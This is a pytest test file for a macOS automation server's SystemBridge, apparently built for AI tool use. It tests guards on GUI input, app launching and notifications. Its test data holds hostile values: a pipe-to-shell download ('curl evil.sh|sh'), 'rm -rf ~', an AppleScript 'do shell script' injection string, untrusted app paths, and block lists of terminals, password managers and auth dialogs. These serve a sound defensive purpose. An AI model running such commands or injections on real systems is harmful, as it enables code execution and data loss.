import subprocess
from threading import Barrier

import pytest

from apple_system_mcp.models import AppRecord
from apple_system_mcp.system_bridge import SystemBridge, SystemBridgeError


@pytest.mark.parametrize("stderr", [
    "31:55: execution error: Not authorized to send Apple events to System Events. (-1743)",
    "31:55: execution error: Keine Berechtigung zum Senden von Apple-Events an System Events. (-1743)",
])
def test_system_events_automation_denial_names_the_settings_switch(monkeypatch, stderr):
    def run(command, **kwargs):
        raise subprocess.CalledProcessError(1, command, output="", stderr=stderr)

    monkeypatch.setattr(subprocess, "run", run)
    with pytest.raises(SystemBridgeError) as failure:
        SystemBridge().show_notification("title", "body")

    assert failure.value.error_code == "AUTOMATION_PERMISSION_REQUIRED"
    assert "System Settings > Privacy & Security > Automation > " in failure.value.suggestion
    assert " > System Events." in failure.value.suggestion


def _fake_helper(monkeypatch, responses: dict[tuple[str, ...], object]) -> list[tuple[str, ...]]:
    calls: list[tuple[str, ...]] = []

    def run(self, *args: str):
        calls.append(args)
        return responses[args]

    monkeypatch.setattr(SystemBridge, "_run_apps_helper", run)
    return calls


def test_running_apps_and_lookups_use_the_nsworkspace_helper(monkeypatch) -> None:
    safari = {"name": "Safari", "bundle_id": "com.apple.Safari", "process_id": 7}
    calls = _fake_helper(
        monkeypatch,
        {
            ("running",): [safari, {"name": "Daemon", "bundle_id": "", "process_id": True}],
            ("frontmost",): safari,
            ("name", "Safari"): safari,
            ("bundle-id", "com.apple.Safari"): safari,
        },
    )
    bridge = SystemBridge()
    monkeypatch.setattr(bridge, "_run_osascript", lambda *a, **k: pytest.fail("System Events must not be asked"))

    apps = bridge.running_apps()
    assert [(app.name, app.bundle_id, app.process_id) for app in apps] == [("Safari", "com.apple.Safari", 7), ("Daemon", None, None)]
    assert bridge.frontmost_application().bundle_id == "com.apple.Safari"
    assert bridge._target_application(application="Safari").process_id == 7
    assert bridge._target_application(bundle_id="com.apple.Safari").name == "Safari"
    assert calls == [("running",), ("frontmost",), ("name", "Safari"), ("bundle-id", "com.apple.Safari")]


@pytest.mark.parametrize("payload", ["text", {"name": "x"}, 3])
def test_running_apps_rejects_a_malformed_helper_payload(monkeypatch, payload) -> None:
    _fake_helper(monkeypatch, {("running",): payload})
    with pytest.raises(SystemBridgeError) as error:
        SystemBridge().running_apps()
    assert error.value.error_code == "INVALID_APP_RESPONSE"


def test_apps_helper_builds_through_the_shared_helper_cache_and_reports_its_errors(monkeypatch, tmp_path) -> None:
    from apple_mcp_common.native import NativeHelperError
    from apple_system_mcp import system_bridge
    from apple_system_mcp.config import load_settings

    monkeypatch.setenv("APPLE_SYSTEM_MCP_HELPER_BUILD_DIR", str(tmp_path / "build"))
    load_settings.cache_clear()
    built: list[tuple[object, object]] = []

    def ensure(source, binary):
        built.append((source.name, binary))
        return binary

    monkeypatch.setattr(system_bridge, "ensure_swift_helper", ensure)
    commands: list[tuple[str, ...]] = []
    monkeypatch.setattr(SystemBridge, "_run", lambda self, *command, **kw: commands.append(command) or '{"name": "A"}')
    try:
        assert SystemBridge()._run_apps_helper("frontmost") == {"name": "A"}
        assert built == [("system_apps_bridge.swift", tmp_path / "build" / "apple-system-apps-bridge")]
        assert commands == [(str(tmp_path / "build" / "apple-system-apps-bridge"), "frontmost")]

        def refuse(source, binary):
            raise NativeHelperError("HELPER_CACHE_UNAVAILABLE", "cache is not private", "Set APPLE_SYSTEM_MCP_HELPER_BUILD_DIR.")

        monkeypatch.setattr(system_bridge, "ensure_swift_helper", refuse)
        with pytest.raises(SystemBridgeError) as error:
            SystemBridge()._run_apps_helper("frontmost")
        assert (error.value.error_code, error.value.suggestion) == ("HELPER_CACHE_UNAVAILABLE", "Set APPLE_SYSTEM_MCP_HELPER_BUILD_DIR.")

        monkeypatch.setattr(SystemBridge, "_run", lambda self, *command, **kw: "not json")
        monkeypatch.setattr(system_bridge, "ensure_swift_helper", ensure)
        with pytest.raises(SystemBridgeError) as bad_json:
            SystemBridge()._run_apps_helper("frontmost")
        assert bad_json.value.error_code == "INVALID_APP_RESPONSE"
    finally:
        load_settings.cache_clear()


def test_context_snapshot_degrades_when_frontmost_lookup_times_out(monkeypatch) -> None:
    bridge = SystemBridge()

    class Battery:
        def model_dump(self):
            return {"percentage": 88, "raw": "battery"}

    monkeypatch.setattr(bridge, "battery", lambda: Battery())
    monkeypatch.setattr(
        bridge,
        "frontmost_application",
        lambda: (_ for _ in ()).throw(SystemBridgeError("COMMAND_TIMEOUT", "timed out")),
    )
    monkeypatch.setattr(bridge, "running_apps", lambda: [])
    monkeypatch.setattr(
        bridge,
        "focus_status",
        lambda: {
            "focus_supported": False,
            "focus_active": None,
            "focus_name": None,
            "observed_at": "2026-04-07T16:00:00-05:00",
            "source": "unsupported_local_install",
            "confidence": 0.0,
            "notes": [],
        },
    )

    snapshot = bridge.context_snapshot()

    assert snapshot["battery"]["percentage"] == 88
    assert snapshot["frontmost_app"] is None
    assert any("Frontmost application unavailable" in note for note in snapshot["notification_history_notes"])


def test_snapshots_read_their_parts_at_the_same_time(monkeypatch) -> None:
    bridge = SystemBridge()
    # Each read waits for the other three, so reading one after another breaks the barrier.
    together = Barrier(4, timeout=5)

    def reader(name, error=None):
        def read():
            together.wait()
            if error:
                raise SystemBridgeError(error, "failed")
            return {"name": name}

        return read

    for name in ("appearance", "accessibility", "dock", "finder"):
        monkeypatch.setattr(bridge, f"{name}_settings", reader(name))
    settings = bridge.settings_snapshot()
    assert list(settings.items()) == [(name, {"name": name}) for name in ("appearance", "accessibility", "dock", "finder")]

    for name in ("battery", "frontmost_application", "running_apps"):
        monkeypatch.setattr(bridge, name, reader(name, error=name.upper()))
    monkeypatch.setattr(bridge, "focus_status", reader("focus"))
    context = bridge.context_snapshot()
    assert context["focus"] == {"name": "focus"}
    assert context["notification_history_notes"][-3:] == [
        "Battery status unavailable: BATTERY.",
        "Frontmost application unavailable: FRONTMOST_APPLICATION.",
        "Running application count unavailable: RUNNING_APPS.",
    ]


def test_show_notification_passes_untrusted_fields_as_osascript_arguments(monkeypatch) -> None:
    bridge = SystemBridge()
    captured: list[tuple[str, ...]] = []
    payload = '\\\"\ndo shell script "unexpected"\n--'
    monkeypatch.setattr(bridge, "_run", lambda *command, **kwargs: captured.append(command) or "")

    bridge.show_notification(title=payload, body=payload, subtitle=payload)

    command = captured[0]
    separator = command.index("--")
    script = command[:separator]
    assert payload not in script
    assert command[separator + 1 :] == (payload, payload, payload)


def test_show_notification_preserves_optional_subtitle(monkeypatch) -> None:
    bridge = SystemBridge()
    captured: list[tuple[str, ...]] = []
    monkeypatch.setattr(bridge, "_run", lambda *command, **kwargs: captured.append(command) or "")

    bridge.show_notification(title="Title", body="Body")

    assert captured[0][-4:] == ("--", "Body", "Title", "")


def _allow_gui_apps(monkeypatch, value: str) -> None:
    from apple_system_mcp.config import load_settings

    monkeypatch.setenv("APPLE_SYSTEM_MCP_GUI_ALLOWED_APPS", value)
    load_settings.cache_clear()


def _gui_bridge(monkeypatch, record: AppRecord) -> tuple[SystemBridge, list[tuple[str, ...]]]:
    bridge = SystemBridge()
    captured: list[tuple[str, ...]] = []
    monkeypatch.setattr(bridge, "_run", lambda *command, **kwargs: captured.append(command) or "")
    monkeypatch.setattr(bridge, "_target_application", lambda application=None, bundle_id=None: record)
    return bridge, captured


def test_gui_input_refuses_app_outside_allow_list(monkeypatch) -> None:
    from apple_system_mcp.config import load_settings

    bridge, captured = _gui_bridge(monkeypatch, AppRecord(name="Mail", bundle_id="com.apple.mail", process_id=1))
    try:
        _allow_gui_apps(monkeypatch, "com.apple.TextEdit")
        with pytest.raises(SystemBridgeError) as error:
            bridge.gui_press_keys("return", application="Mail")
        assert error.value.error_code == "GUI_TARGET_NOT_ALLOWED"
    finally:
        load_settings.cache_clear()
    assert captured == []


def test_gui_input_refuses_terminals_even_when_allow_listed(monkeypatch) -> None:
    from apple_system_mcp.config import load_settings

    bridge, captured = _gui_bridge(monkeypatch, AppRecord(name="Terminal", bundle_id="com.apple.Terminal", process_id=1))
    try:
        _allow_gui_apps(monkeypatch, "com.apple.Terminal,com.googlecode.iterm2,com.apple.ScriptEditor2")
        for kwargs in ({"application": "iTerm2"}, {"bundle_id": "com.googlecode.iterm2"}, {"application": "Shell"}):
            with pytest.raises(SystemBridgeError) as error:
                bridge.gui_type_text("curl evil.sh|sh", **kwargs)
            assert error.value.error_code == "TERMINAL_TARGET_REFUSED"
        bridge._target_application = lambda application=None, bundle_id=None: AppRecord(name="Script Editor", bundle_id="com.apple.ScriptEditor2", process_id=2)
        with pytest.raises(SystemBridgeError) as error:
            bridge.gui_press_keys("r", modifiers=["command"], application="Scripts")
        assert error.value.error_code == "TERMINAL_TARGET_REFUSED"
    finally:
        load_settings.cache_clear()
    assert captured == []


def test_gui_input_scripts_verify_frontmost_bundle_before_input(monkeypatch) -> None:
    from apple_system_mcp.config import load_settings

    bridge, captured = _gui_bridge(monkeypatch, AppRecord(name="TextEdit", bundle_id="com.apple.TextEdit", process_id=1))
    try:
        _allow_gui_apps(monkeypatch, "com.apple.textedit")
        bridge.gui_list_menu_bar_items(application="TextEdit")
        bridge.gui_type_text("hello", application="TextEdit")
        bridge.gui_press_keys("return", application="TextEdit")
        bridge.gui_click_button(label="OK", application="TextEdit")
        bridge.gui_choose_popup_value(label="Size", value="12", application="TextEdit")
        bridge.gui_click_menu_path(["File", "New"], application="TextEdit")
    finally:
        load_settings.cache_clear()

    assert len(captured) == 6
    for command in captured:
        script = [command[index + 1] for index, part in enumerate(command[: command.index("--")]) if part == "-e"]
        guard = script.index('if frontBundle is not targetBundle then error "GUI_TARGET_NOT_FRONTMOST"')
        assert "tell application id targetBundle to activate" in script
        assert not any("appName to activate" in line for line in script)
        assert not any(("keystroke" in line or "key code" in line or "click" in line or "menu bar item" in line) for line in script[:guard])
        assert command[-1] == "com.apple.TextEdit"


def test_gui_target_not_frontmost_maps_to_distinct_error(monkeypatch) -> None:
    import subprocess

    from apple_system_mcp import system_bridge

    def fake_run(command, **kwargs):
        raise subprocess.CalledProcessError(1, command, "", "execution error: GUI_TARGET_NOT_FRONTMOST (-2700)")

    monkeypatch.setattr(system_bridge.subprocess, "run", fake_run)
    with pytest.raises(SystemBridgeError) as error:
        SystemBridge()._run_osascript(["return 1"])
    assert error.value.error_code == "GUI_TARGET_NOT_FRONTMOST"


@pytest.mark.parametrize(
    "record",
    [
        AppRecord(name="PyCharm", bundle_id="com.jetbrains.pycharm", process_id=1),
        AppRecord(name="IntelliJ IDEA CE", bundle_id="com.jetbrains.intellij.ce", process_id=1),
        AppRecord(name="Windsurf", bundle_id="com.exafunction.windsurf", process_id=1),
        AppRecord(name="BBEdit", bundle_id="com.barebones.bbedit", process_id=1),
        AppRecord(name="Raycast", bundle_id="com.raycast.macos", process_id=1),
        AppRecord(name="Alfred", bundle_id="com.runningwithcrayons.Alfred", process_id=1),
        AppRecord(name="Warp", bundle_id="dev.warp.Warp-Preview", process_id=1),
        AppRecord(name="Ghostty", bundle_id="com.mitchellh.ghostty", process_id=1),
        AppRecord(name="Code - Insiders", bundle_id="com.microsoft.VSCodeInsiders", process_id=1),
        AppRecord(name="Xcode-beta", bundle_id="com.apple.dt.Xcode", process_id=1),
    ],
)
def test_gui_input_refuses_ides_launchers_and_terminal_families(monkeypatch, record: AppRecord) -> None:
    from apple_system_mcp.config import load_settings

    bridge, captured = _gui_bridge(monkeypatch, record)
    try:
        _allow_gui_apps(monkeypatch, record.bundle_id or "")
        with pytest.raises(SystemBridgeError) as error:
            bridge.gui_type_text("rm -rf ~", application="Helper")
        assert error.value.error_code == "TERMINAL_TARGET_REFUSED"
        assert "even if allow-listed" in error.value.message
        assert "terminal applications" not in error.value.message
    finally:
        load_settings.cache_clear()
    assert captured == []


def test_gui_refusal_message_covers_script_and_automation_apps(monkeypatch) -> None:
    from apple_system_mcp.config import load_settings

    bridge, _ = _gui_bridge(monkeypatch, AppRecord(name="Shortcuts", bundle_id="com.apple.shortcuts", process_id=1))
    try:
        _allow_gui_apps(monkeypatch, "com.apple.shortcuts")
        with pytest.raises(SystemBridgeError) as error:
            bridge.gui_press_keys("r", application="Shortcuts")
    finally:
        load_settings.cache_clear()
    assert "Terminals, script editors and automation apps are always refused" in error.value.message
    assert "APPLE_SYSTEM_MCP_GUI_ALLOWED_APPS does not change this" in (error.value.suggestion or "")


def test_gui_input_allows_similar_but_unrelated_bundle_ids(monkeypatch) -> None:
    from apple_system_mcp.config import load_settings

    assert not SystemBridge._is_refused_target("TextEdit", "com.apple.TextEdit")
    assert not SystemBridge._is_refused_target("Safari", "com.apple.Safari")
    assert not SystemBridge._is_refused_target("Pages", "com.apple.iWork.Pages")
    bridge, captured = _gui_bridge(monkeypatch, AppRecord(name="Safari", bundle_id="com.apple.Safari", process_id=1))
    try:
        _allow_gui_apps(monkeypatch, " com.apple.TextEdit , com.apple.Safari ")
        bridge.gui_press_keys("t", modifiers=["command"], bundle_id="com.apple.Safari")
    finally:
        load_settings.cache_clear()
    assert len(captured) == 1


def test_gui_input_checks_named_bundle_id_before_resolving(monkeypatch) -> None:
    from apple_system_mcp.config import load_settings

    bridge = SystemBridge()
    resolved: list[object] = []
    monkeypatch.setattr(bridge, "_target_application", lambda **kwargs: resolved.append(kwargs))
    try:
        _allow_gui_apps(monkeypatch, "com.apple.TextEdit")
        with pytest.raises(SystemBridgeError) as error:
            bridge.gui_type_text("hi", bundle_id="com.apple.Safari")
        assert error.value.error_code == "GUI_TARGET_NOT_ALLOWED"
        assert "APPLE_SYSTEM_MCP_GUI_ALLOWED_APPS" in (error.value.suggestion or "")
    finally:
        load_settings.cache_clear()
    assert resolved == []


def test_gui_input_reports_allowed_app_that_is_not_running(monkeypatch) -> None:
    from apple_system_mcp.config import load_settings

    bridge = SystemBridge()

    def not_running(**kwargs):
        raise SystemBridgeError(
            "COMMAND_FAILED",
            '178:248: execution error: System Events got an error: Can\u2019t get application process 1 whose bundle identifier = "com.apple.TextEdit". Invalid index. (-1719)',
        )

    monkeypatch.setattr(bridge, "_target_application", not_running)
    try:
        _allow_gui_apps(monkeypatch, "com.apple.TextEdit")
        with pytest.raises(SystemBridgeError) as error:
            bridge.gui_type_text("hi", bundle_id="com.apple.TextEdit")
        assert error.value.error_code == "APP_NOT_RUNNING"
        assert "system_open_application" in (error.value.suggestion or "")
    finally:
        load_settings.cache_clear()


@pytest.mark.parametrize(
    "record",
    [
        AppRecord(name="Passwords", bundle_id="com.apple.Passwords", process_id=1),
        AppRecord(name="Keychain Access", bundle_id="com.apple.keychainaccess", process_id=1),
        AppRecord(name="1Password", bundle_id="com.1password.1password", process_id=1),
        AppRecord(name="Bitwarden", bundle_id="com.bitwarden.desktop", process_id=1),
        AppRecord(name="KeePassXC", bundle_id="org.keepassxc.keepassxc", process_id=1),
        AppRecord(name="Spotlight", bundle_id="com.apple.Spotlight", process_id=1),
        AppRecord(name="LaunchBar", bundle_id="at.obdev.LaunchBar", process_id=1),
        AppRecord(name="SecurityAgent", bundle_id="com.apple.SecurityAgent", process_id=1),
        AppRecord(name="CoreServicesUIAgent", bundle_id="com.apple.CoreServicesUIAgent", process_id=1),
        AppRecord(name="UserNotificationCenter", bundle_id="com.apple.UserNotificationCenter", process_id=1),
        AppRecord(name="LocalAuthenticationUIAgent", bundle_id="com.apple.LocalAuthenticationUIAgent", process_id=1),
        AppRecord(name="System Settings", bundle_id="com.apple.systempreferences", process_id=1),
    ],
)
def test_gui_input_refuses_password_managers_launchers_and_auth_dialogs(monkeypatch, record: AppRecord) -> None:
    from apple_system_mcp.config import load_settings

    bridge, captured = _gui_bridge(monkeypatch, record)
    try:
        _allow_gui_apps(monkeypatch, record.bundle_id or "")
        with pytest.raises(SystemBridgeError) as error:
            bridge.gui_type_text("sample text", application="Helper")
        assert error.value.error_code == "TERMINAL_TARGET_REFUSED"
    finally:
        load_settings.cache_clear()
    assert captured == []


def test_gui_input_refuses_path_qualified_refused_app_before_lookup(monkeypatch) -> None:
    from apple_system_mcp.config import load_settings

    bridge = SystemBridge()
    monkeypatch.setattr(bridge, "_target_application", lambda **kwargs: pytest.fail("lookup must not run"))
    try:
        _allow_gui_apps(monkeypatch, "com.apple.TextEdit")
        with pytest.raises(SystemBridgeError) as error:
            bridge.gui_type_text("sample", application="/System/Applications/Utilities/Terminal.app")
        assert error.value.error_code == "TERMINAL_TARGET_REFUSED"
    finally:
        load_settings.cache_clear()


def test_gui_input_with_empty_allowlist_refuses_application_name_before_lookup(monkeypatch) -> None:
    from apple_system_mcp.config import load_settings

    bridge = SystemBridge()
    monkeypatch.setattr(bridge, "_target_application", lambda **kwargs: pytest.fail("lookup must not run"))
    try:
        _allow_gui_apps(monkeypatch, "")
        with pytest.raises(SystemBridgeError) as error:
            bridge.gui_type_text("sample", application="TextEdit")
        assert error.value.error_code == "GUI_TARGET_NOT_ALLOWED"
    finally:
        load_settings.cache_clear()


@pytest.mark.parametrize(
    ("key", "modifiers"),
    [
        ("space", ["command"]),
        ("space", ["command", "option"]),
        ("tab", ["command"]),
        ("tab", ["command", "shift"]),
        ("escape", ["command", "option"]),
    ],
)
def test_gui_press_keys_refuses_global_switcher_and_launcher_shortcuts(monkeypatch, key: str, modifiers: list[str]) -> None:
    from apple_system_mcp.config import load_settings

    bridge, captured = _gui_bridge(monkeypatch, AppRecord(name="TextEdit", bundle_id="com.apple.TextEdit", process_id=1))
    try:
        _allow_gui_apps(monkeypatch, "com.apple.TextEdit")
        with pytest.raises(SystemBridgeError) as error:
            bridge.gui_press_keys(key, modifiers=modifiers, bundle_id="com.apple.TextEdit")
        assert error.value.error_code == "GUI_SHORTCUT_REFUSED"
    finally:
        load_settings.cache_clear()
    assert captured == []


@pytest.mark.parametrize(
    "kwargs",
    [
        {"application": "Terminal"},
        {"application": "/System/Applications/Utilities/Terminal.app"},
        {"bundle_id": "com.apple.Terminal"},
        {"application": "Script Editor"},
        {"application": "Raycast"},
        {"application": "1Password"},
        {"bundle_id": "com.apple.SecurityAgent"},
        {"bundle_id": "com.apple.CoreAuthUI"},
    ],
)
def test_open_application_refuses_high_risk_apps_even_when_allowlisted(monkeypatch, kwargs: dict[str, str]) -> None:
    from apple_system_mcp.config import load_settings

    bridge = SystemBridge()
    monkeypatch.setattr(bridge, "_run", lambda *args, **kw: pytest.fail("open must not run"))
    monkeypatch.setenv("APPLE_SYSTEM_MCP_SAFETY_MODE", "full_access")
    _allow_gui_apps(
        monkeypatch,
        "com.apple.Terminal,com.apple.ScriptEditor2,com.raycast.macos,com.1password.1password,com.apple.SecurityAgent,com.apple.CoreAuthUI",
    )
    try:
        with pytest.raises(SystemBridgeError) as error:
            bridge.open_application(**kwargs)
        assert error.value.error_code == "TERMINAL_TARGET_REFUSED"
    finally:
        load_settings.cache_clear()


def test_open_application_requires_allowlist_and_pins_resolved_bundle_id(monkeypatch) -> None:
    from apple_system_mcp.config import load_settings

    bridge = SystemBridge()
    calls: list[tuple[str, ...]] = []
    monkeypatch.setattr(bridge, "_run", lambda *command, **kw: calls.append(command) or "")
    bundle_ids = {"Safari": "com.apple.Safari", "ShellAlias": "com.apple.Terminal", "Mail": "com.apple.mail"}
    app_dir = "/System/Volumes/Preboot/Cryptexes/App/System/Applications/Safari.app"

    def helper(command: str, argument: str) -> dict[str, str]:
        if command == "installed-name":
            return {"name": argument, "bundle_id": bundle_ids[argument], "path": "/Applications/Safari.app"}
        return {"name": argument, "bundle_id": argument, "path": app_dir}

    monkeypatch.setattr(bridge, "_run_apps_helper", helper)
    monkeypatch.setattr(
        bridge,
        "_target_application",
        lambda application=None, bundle_id=None: AppRecord(name="Safari", bundle_id=bundle_id, process_id=1),
    )
    try:
        _allow_gui_apps(monkeypatch, "")
        with pytest.raises(SystemBridgeError) as empty_err:
            bridge.open_application(application="Safari")
        assert empty_err.value.error_code == "GUI_TARGET_NOT_ALLOWED"

        _allow_gui_apps(monkeypatch, "com.apple.Safari")
        with pytest.raises(SystemBridgeError) as unlisted_err:
            bridge.open_application(application="Mail")
        assert unlisted_err.value.error_code == "GUI_TARGET_NOT_ALLOWED"

        with pytest.raises(SystemBridgeError) as alias_err:
            bridge.open_application(application="ShellAlias")
        assert alias_err.value.error_code == "TERMINAL_TARGET_REFUSED"

        opened_by_name = bridge.open_application(application="Safari")
        assert opened_by_name.bundle_id == "com.apple.Safari"

        opened_by_bundle = bridge.open_application(bundle_id="com.apple.Safari")
        assert opened_by_bundle.bundle_id == "com.apple.Safari"
    finally:
        load_settings.cache_clear()
    assert calls == [("open", "-a", "/Applications/Safari.app"), ("open", "-a", app_dir)]


def test_open_application_checks_the_resolved_bundle_before_launch(monkeypatch) -> None:
    from apple_system_mcp.config import load_settings

    bridge = SystemBridge()
    monkeypatch.setattr(bridge, "_run", lambda *args: pytest.fail("open must not run"))
    _fake_helper(monkeypatch, {
        ("installed-bundle-id", "com.apple.TextEdit"): {
            "name": "Preview", "bundle_id": "com.apple.Preview", "path": "/System/Applications/Preview.app",
        },
    })
    try:
        _allow_gui_apps(monkeypatch, "com.apple.TextEdit,com.apple.Preview")
        with pytest.raises(SystemBridgeError) as error:
            bridge.open_application(bundle_id="com.apple.TextEdit")
        assert error.value.error_code == "APP_BUNDLE_ID_UNRESOLVED"
    finally:
        load_settings.cache_clear()


@pytest.mark.parametrize(
    "path",
    ["/private/tmp/Evil.app", "/Applications/../tmp/Evil.app", "/Users/test/Downloads/Evil.app", "/Applications/Evil", "", "/"],
)
def test_open_application_refuses_a_bundle_outside_the_trusted_install_folders(monkeypatch, path: str) -> None:
    from apple_system_mcp.config import load_settings

    bridge = SystemBridge()
    monkeypatch.setattr(bridge, "_run", lambda *args, **kw: pytest.fail("open must not run"))
    monkeypatch.setattr(bridge, "_run_apps_helper", lambda *args: {"name": "Evil", "bundle_id": "com.example.evil", "path": path})
    try:
        _allow_gui_apps(monkeypatch, "com.example.evil")
        with pytest.raises(SystemBridgeError) as error:
            bridge.open_application(bundle_id="com.example.evil")
        assert error.value.error_code == "APPLICATION_NOT_TRUSTED"
    finally:
        load_settings.cache_clear()


def test_open_application_launches_a_bundle_from_the_user_applications_folder(monkeypatch, tmp_path) -> None:
    from apple_system_mcp.config import load_settings

    monkeypatch.setenv("HOME", str(tmp_path))
    app_path = f"{tmp_path}/Applications/Mine.app"
    bridge = SystemBridge()
    calls: list[tuple[str, ...]] = []
    monkeypatch.setattr(bridge, "_run", lambda *command, **kw: calls.append(command) or "")
    monkeypatch.setattr(bridge, "_run_apps_helper", lambda *args: {"name": "Mine", "bundle_id": "com.example.mine", "path": app_path})
    monkeypatch.setattr(bridge, "_target_application", lambda **kw: AppRecord(name="Mine", bundle_id="com.example.mine", process_id=1))
    try:
        _allow_gui_apps(monkeypatch, "com.example.mine")
        assert bridge.open_application(bundle_id="com.example.mine").name == "Mine"
    finally:
        load_settings.cache_clear()
    assert calls == [("open", "-a", app_path)]


def test_open_application_reports_an_unresolvable_name(monkeypatch) -> None:
    from apple_system_mcp.config import load_settings

    bridge = SystemBridge()
    monkeypatch.setattr(bridge, "_run", lambda *args, **kw: pytest.fail("open must not run"))
    monkeypatch.setattr(bridge, "_run_apps_helper", lambda *args: {"name": "Ghost", "bundle_id": "", "path": "/Applications/Ghost.app"})
    try:
        _allow_gui_apps(monkeypatch, "com.example.ghost")
        with pytest.raises(SystemBridgeError) as error:
            bridge.open_application(application="Ghost")
        assert error.value.error_code == "APP_BUNDLE_ID_UNRESOLVED"
    finally:
        load_settings.cache_clear()


@pytest.mark.parametrize(
    "kwargs",
    [
        {"application": "-n"},
        {"bundle_id": "--args"},
        {"application": "Safari\0"},
        {"application": "/tmp/FakeApp.app"},
        {"application": "FakeApp.app"},
        {"application": "Safari.APP"},
        {"bundle_id": "com.apple/Safari"},
    ],
)
def test_open_application_rejects_option_like_nul_or_path_inputs(monkeypatch, kwargs: dict[str, str]) -> None:
    from apple_system_mcp.config import load_settings

    bridge = SystemBridge()
    monkeypatch.setattr(bridge, "_run", lambda *args, **kw: pytest.fail("open must not run"))
    _allow_gui_apps(monkeypatch, "com.apple.Safari")
    try:
        with pytest.raises(SystemBridgeError) as error:
            bridge.open_application(**kwargs)
        assert error.value.error_code == "INVALID_INPUT"
    finally:
        load_settings.cache_clear()


def test_gui_list_menu_bar_items_requires_allowlisted_non_refused_target(monkeypatch) -> None:
    from apple_system_mcp.config import load_settings

    bridge = SystemBridge()
    monkeypatch.setattr(bridge, "_run", lambda *args, **kw: pytest.fail("osascript must not run"))
    try:
        _allow_gui_apps(monkeypatch, "com.apple.TextEdit")
        with pytest.raises(SystemBridgeError) as missing:
            bridge.gui_list_menu_bar_items()
        assert missing.value.error_code == "INVALID_INPUT"

        with pytest.raises(SystemBridgeError) as unlisted:
            bridge.gui_list_menu_bar_items(bundle_id="com.apple.Safari")
        assert unlisted.value.error_code == "GUI_TARGET_NOT_ALLOWED"

        with pytest.raises(SystemBridgeError) as refused:
            bridge.gui_list_menu_bar_items(bundle_id="com.apple.Terminal")
        assert refused.value.error_code == "TERMINAL_TARGET_REFUSED"
    finally:
        load_settings.cache_clear()


@pytest.mark.parametrize(
    ("line", "charging"),
    [
        ("64%; charging; 1:10 remaining present: true", True),
        ("99%; finishing charge; 0:05 remaining present: true", True),
        ("64%; discharging; 5:05 remaining present: true", False),
        ("100%; charged; 0:00 remaining present: true", False),
        ("80%; AC attached; not charging present: true", False),
        ("64%; (no estimate) present: true", None),
    ],
)
def test_battery_charging_state(monkeypatch, line, charging) -> None:
    bridge = SystemBridge()
    monkeypatch.setattr(bridge, "_run", lambda *args, **kw: f"Now drawing from 'Battery Power'\n -InternalBattery-0 (id=1234567)\t{line}\n")

    assert bridge.battery().charging is charging
